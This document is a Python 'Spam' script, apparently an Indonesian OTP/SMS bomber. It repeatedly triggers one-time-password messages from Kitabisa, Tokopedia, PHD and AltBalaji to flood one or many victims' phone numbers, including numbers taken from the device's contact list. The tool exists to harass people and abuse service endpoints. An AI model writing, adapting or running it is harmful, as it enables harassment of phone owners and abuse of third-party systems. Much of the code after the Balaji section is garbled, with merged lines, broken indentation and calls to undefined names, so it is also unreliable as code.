#!/usr/bin/python
import requests, random, json, time, sys, os, re

class Spam:
    def __init__(self, nomer):
        self.nomer = nomer

    def kitabisa(self):
        try:
            hasil = requests.get(f'https://core.ktbs.io/v2/user/registration/otp/{self.nomer}')
            if hasil.status_code == 200:
                return f'\x1b[92mSpamm Kitabisa {self.nomer} Success!'
            else:
                return f'\x1b[91mSpamm Kitabisa {self.nomer} Fail!'
        except Exception as e:
            return f'\x1b[91mError: {e}'

    def tokped(self):
        try:
            # Random User-Agent from file (if file exists)
            rands = random.choice(open('ua.txt').readlines()).strip() if os.path.exists('ua.txt') else 'Python-requests/2.31.0'
            
            headers = {
                'User-Agent': rands,
                'Accept-Encoding': 'gzip, deflate',
                'Connection': 'keep-alive',
                'Origin': 'https://accounts.tokopedia.com',
                'Accept': 'application/json, text/javascript, */*; q=0.01',
                'X-Requested-With': 'XMLHttpRequest',
                'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'
            }
            
            regist = requests.get(f'https://accounts.tokopedia.com/otp/c/page?otp_type=116&msisdn={self.nomer}', headers=headers).text
            Token = re.search(r'<input id="Token" value="(.*?)" type="hidden">', regist)
            Token = Token.group(1) if Token else ''
            
            formulir = {
                "otp_type": "116",
                "msisdn": self.nomer,
                "tk": Token,
                "email": '',
                "original_param": "",
                "user_id": "",
                "signature": "",
                "number_otp_digit": "6"
            }
            
            req = requests.post('https://accounts.tokopedia.com/otp/c/ajax/request-wa', headers=headers, data=formulir).text
            if 'Anda sudah melakukan 3 kali pengiriman kode' in req:
                return f'\x1b[91mSpamm Tokped {self.nomer} Fail!'
            else:
                return f'\x1b[92mSpamm Tokped {self.nomer} Success!'
        except Exception as e:
            return f'\x1b[91mError: {e}'

    def phd(self):
        try:
            param = {'phone_number': self.nomer}
            r = requests.post('https://www.phd.co.id/en/users/sendOTP', data=param)
            if r.status_code == 200:
                return f'\x1b[92mSpamm PHD {self.nomer} Success!'
            else:
                return f'\x1b[91mSpamm PHD {self.nomer} Fail!'
        except Exception as e:
            return f'\x1b[91mError: {e}'
     
    def balaji(self):
        urlb="https://api.cloud.altbalaji.co
m/accounts/mobile/verify?domain=ID"                 kod="62"
        ata={
                "country_code":kod,
                "phone_number":self.nomer               }
                
                head={                                "Content-Length":f"{len(str(ata))}",                                                    "Accept":"application/json, text/plain, */*",                                           "Origin":"https://lite.altbalaji.com",                                                  "Save-Data":"on",
            "User-Agent":"Mozilla/5.0 (Linux; Android 8.1.0; vivo 1718) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/75.0.3770.89 Mobile Safari/537.36",
            "Content-Type":"application/json;charset=UTF-8",
            "Referer":"https://lite.altbalaji.com/subscribe?progress=input",
            "Accept-Encoding":"gzip, deflate, br",
            "Accept-Language":"en-IN,en;q=0.9,en-GB;q=0.8,en-US;q=0.7,hi;q=0.6"
            }
            req=requests.post(urlb,data=json.dumps(ata),headers=head)
        if '{"status":"ok"}' in req.text:
            return f'\x1b[92mSpamm BALAJI {self.nomer} {h}Success!'
        else:
            return f'\x1b[92mSpamm BALAJI {self.nomer} {m}Fail!'    
            
            
            def apakah():                                   while True:                                     lan=str(input(k+'\tWant more? y/n : '+h))                                               if( lan == 'y' or lan == 'Y'):                  jnspam()
        elif(lan == 'n' or lan == 'N'):                 print(p)                                    break
        else:
            continue
            
            ef files():                                    fil=str(input(k+'\tFile : '+h))             if fil in os.listdir(os.getcwd()):              l=open(fil,'r').readlines()                 js=int(input(k+'\tTotal spam : '+h))        dly=int(input(k+'\tDelay : '+h))            for pp in range(js):                            for d in range(len(l)-1):                       io=l[d].split('\n')[0]                      z=spam(io)                                  if jns == 'ktbs':                               print('\t'+z.spam().__str__())                                                      elif jns == 'tkpd':                             print('\t'+z.tokped().__str__())                                                    elif jns == 'blji':                             print('\t'+z.balaji().__str__())                                                    elif jns == 'smua':                             print('\t'+z.spam().__st
r__())
                    print('\t'+z.tokped().__str__())
                    print('\t'+z.balaji().__str__())                                                        print('\t'+z.phd().__str
__())                                                           print('\t'+z.TokoTalk().__str__())
                elif jns == 'pehd':                             print('\t'+z.phd().__str
__())                                                       elif jns == 'ttk':
                    print('\t'+z.TokoTalk().
__str__())
   else:                          
                 print()              
                   time.sleep(dly)          
           apakah()             
                   else:                      
     print(m+f'\tFile {fil} doesn`t exist')
     
     
          def single():                                   nomer=str(input(k+'\tPhone number : '+h))                                               jm=int(input(k+'\tTotal spam : '+h))        dly=int(input(k+'\tDelay : '+h))            for oo in range(jm):                            z=spam(nomer)                               if jns == 'ktbs':                               print('\t'+z.spam().__str__())          elif jns == 'tkpd':                             print('\t'+z.tokped())                  elif jns == 'blji':
            print('\t'+z.balaji())
        elif jns == 'smua':
            print('\t'+z.spam().__str__())
            print('\t'+z.tokped())
            print('\t'+z.balaji())
            print('\t'+z.phd())
            print('\t'+z.TokoTalk())
        elif jns == 'pehd':
            print('\t'+z.phd())
        elif jns == 'ttk':                              print('\t'+z.TokoTalk())
        else:
            print()
        time.sleep(dly)
    apakah()
    
        def multi():
    nomer=[]
    jum=int(input(k+'\tTotal number : '+h))
    for i in range(jum):
        nomer.append(str(input(k+f'\tNumber
-{i+1} : '+h)))
    spm=int(input(k+'\tTotal spam : '+h))       dly=int(input(k+'Delay : '+h))
    kk=len(nomer)
    for i in range(spm):
        for ss in range(kk):
            z=spam(nomer[ss])
            if jns == 'ktbs':
                print('\t'+z.spam().__str__())                                                      elif jns == 'tkpd':                             print('\t'+z.tokped())                  elif jns == 'blji':                             print('\t'+z.balaji())                  elif jns == 'smua':                             print('\t'+z.spam().__str__())                                                          print('\t'+z.tokped())                      print('\t'+z.balaji())                      print('\t'+z.phd())                         print('\t'+z.TokoTalk())
            elif jns == 'pehd':
                print('\t'+z.phd())                     elif jns == 'ttk':                              print('\t'+z.TokoTalk())                else:                                           print()
        time.sleep(dly)
    apakah()
    
    def logo():                                     os.system('clear')                          auth=m+'  Author : '+k+'./kitsune'          # jika ingin m3namambah kan variabel dan mengubah data variabel kitsune bisa menambahkan %s menambahkan variabel terus di ubah menjjadu string, %d = mengubah data menjadi decimal , %i = mengubah data menjadi integer
    return '''
%s╭━┳━╭━╭━╮%s╮╲╲╲╲╲╲%s╔═╗╔═╗╔═╗╔╦╗
%s┃┈┈┈┣▅╋▅┫┃%s╲╲╲╲╲╲%s╚═╗╠═╝╠═╣║║║
%s┃┈┃┈╰━╰━━━━━━╮%s╲╲%s╚═╝╩  ╩ ╩╩ ╩
%s╰┳╯┈┈┈┈┈┈┈┈┈◢▉◣%s╲%s╔═╗╔╦╗╔═╗
%s╲┃┈┈┈┈┈┈┈┈┈┈▉▉▉%s╲%s╚═╗║║║╚═╗
%s╲┃┈┈┈┈┈┈┈┈┈┈◥▉◤%s╲%s╚═╝╩ ╩╚═╝
%s╲┃┈┈┈┈╭━┳━━━━╯%s╲╲%s╦ ╦╦ ╦╔═╗╔╦╗╔═╗╔═╗╔═╗╔═╗
%s╲┣━━━━━━┫%s╲╲╲╲╲╲╲%s║║║╠═╣╠═╣ ║ ╚═╗╠═╣╠═╝╠═╝
%s╲┃┈┈┈┈┈┈┃%s╲╲╲╲╲╲╲%s╚╩╝╩ ╩╩ ╩ ╩ ╚═╝╩ ╩╩  ╩
%s''' % (k,m,h,k,m,h,k,m,h,k,m,h,k,m,h,k,m,h,k,m,h,k,m,h,k,m,h,auth)
# -----------------------------------------------------------

def termux():                                   os.system('termux-contact-list > .contact')                                             po=json.loads(open('.contact','r').read())                                              lenpo=len(po)                               for poh in range(lenpo):
        print(m+str(poh+1)+' '+k+po[poh]['name'])
    nj=po[int(input(u+'\tchoose > '+h))-1]['number']
    dly=int(input(u+'\tDelay > '+h))            for w in range(int(input(u+'\tTotal spam
 : '+h))):                                          z=spam(nj)
        if jns == 'ktbs':                               print('\t'+z.spam().__str__())
        elif jns == 'tkpd':
            print('\t'+z.tokped())                  elif jns == 'blji':
            print('\t'+z.balaji())                  elif jns == 'smua':
            print('\t'+z.spam().__str__())
            print('\t'+z.tokped())
            print('\t'+z.balaji())                      print('\t'+z.phd())
            print('\t'+z.TokoTalk())                elif jns == 'pehd':                             print('\t'+z.phd())                     elif jns == 'ttk':
            print('\t'+z.TokoTalk())                time.sleep(dly)                         apakah()
            
      
               def main():                                     print(logo())                               print(b+'╔══════════════════════════════\n'+b+'║'+h+'〘 '+m+'MODE '+h+'〙\n'+b+'╠══════════════════════════════'+b+'\n║'+m+'『'+h+'▣'+m+'』'+bm+' Back\n'+b+'╠══════════════════════════════'+b+'\n║'+m+'『'+h+'1'+m+'』 '+bm+'Single Number\n'+b+'║'+m+'『'+h+'2'+m+'』 '+bm+'Multi Number\n'+b+'║'+m+'『'+h+'3'+m+'』 '+bm+'Load number from file\n'+b+'║'+m+'『'+h+'4'+m+'』 '+bm+'Select number from contact\n'+b+'╠══════════════════════════════')
            
            pil=str(input(b+'╚══'+m+'〙'+u+'Mode'+m+
' ▶ '+h))
    if( pil == '1' or pil == '01'):
        single()
    elif( pil == '2' or pil == '02'):               multi()                                 elif( pil == '3' or pil == '03'):               files()                                 elif( pil == '4' or pil == '04'):               termux()                                elif( pil == '0' or pil == '00'):               jnspam()                                else:                                           print(m+'             Don`t leave it blank')                                            time.sleep(2)                               main()
    
    def jnspam():                                   global jns                                  print(logo())                               print(b+'╔══════════════════════════════\n'+b+'║'+h+'〘 '+m+'SPAM '+h+'〙\n'+b+'╠══════════════════════════════'+b+'\n║'+m+'『'+h+'▣'+m+'』'+bm+' Exit\n'+b+'╠══════════════════════════════'+b+'\n║'+m+'『'+h+'1'+m+'』 '+bm+'All\n'+b+'║'+m+'『'+h+'2'+m+'』 '+bm+'PHD\n'+b+'║'+m+'『'+h+'3'+m+'』 '+bm+'KitaBisa\n'+b+'║'+m+'『'+h+'4'+m+'』 '+bm+'Tokopedia\n'+b+'║'+m+'『'+h+'5'+m+'』 '+bm+'TokoTalk (Unlimited)\n'+b+'║'+m+'『'+h+'6'+m+'』 '+bm+'Balaji (Without +62 or 0)\n'+b+'╠══════════════════════════════')
    
    while True:                                     oy=str(input(b+'╚══'+m+'〙'+u+'Spam'+m+' ▶ '+h))                                        if( oy == '1' or oy == '01' ):                  jns='smua'                                  break                                   elif( oy == '2' or oy == '02' ):                jns='pehd'                                  break                                   elif( oy == '3' or oy == '03' ):                jns='ktbs'
            break                                   elif( oy == '4' or oy == '04' ):                jns='tkpd'                                  break                                   elif( oy == '5' or oy == '05' ):                jns='ttk'                                   break                                   elif( oy == '6' or oy == '06' ):
            jns='blji'
            break                                   elif( oy == '0' or oy == '00' ):                sys.exit()                              else:                                           print(m+'             Don`t leave it blank')                                            continue                            main()                                  if __name__ == '__main__':                      jnspam()
     
            